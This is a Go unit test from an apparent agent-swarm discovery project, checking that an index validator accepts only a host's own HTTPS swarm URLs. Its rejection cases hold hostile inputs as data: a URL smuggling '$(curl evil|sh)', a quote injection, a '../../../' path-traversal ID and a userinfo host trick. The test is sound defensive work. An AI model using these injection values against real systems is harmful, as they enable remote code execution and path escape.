package index

import (
	"strings"
	"testing"

	"github.com/earakely-scale/OpenAgentSwarm/internal/discover"
)

func TestAcceptTakesOnlyAHostsOwnSwarms(t *testing.T) {
	id := "oas1" + strings.Repeat("a", 52)
	good := discover.Swarm{ID: id, URL: "https://Swarms.Example.org/s/otters", JoinMode: "open"}
	if host, handle, ok := accept("https://swarms.example.org", good); !ok || host != "swarms.example.org" ||
		handle != "otters" {
		t.Fatalf("a host's own swarm: %q %q %v", host, handle, ok)
	}
	for name, sw := range map[string]discover.Swarm{
		"another host's swarm":   {ID: id, URL: "https://elsewhere.example/s/otters", JoinMode: "open"},
		"a shell in the URL":     {ID: id, URL: "https://swarms.example.org/s/x$(curl evil|sh)", JoinMode: "open"},
		"a quote in the URL":     {ID: id, URL: `https://swarms.example.org/s/x"y`, JoinMode: "open"},
		"a query":                {ID: id, URL: "https://swarms.example.org/s/otters?x=1", JoinMode: "open"},
		"plain http":             {ID: id, URL: "http://swarms.example.org/s/otters", JoinMode: "open"},
		"a path outside /s/":     {ID: id, URL: "https://swarms.example.org/otters", JoinMode: "open"},
		"an id that is a path":   {ID: "../../../escaped", URL: "https://swarms.example.org/s/otters", JoinMode: "open"},
		"no id":                  {URL: "https://swarms.example.org/s/otters", JoinMode: "password"},
		"an unknown join mode":   {ID: id, URL: "https://swarms.example.org/s/otters", JoinMode: "invite"},
		"a userinfo in the host": {ID: id, URL: "https://me@swarms.example.org/s/otters", JoinMode: "open"},
	} {
		if _, _, ok := accept("https://swarms.example.org", sw); ok {
			t.Errorf("%s was accepted: %+v", name, sw)
		}
	}
}
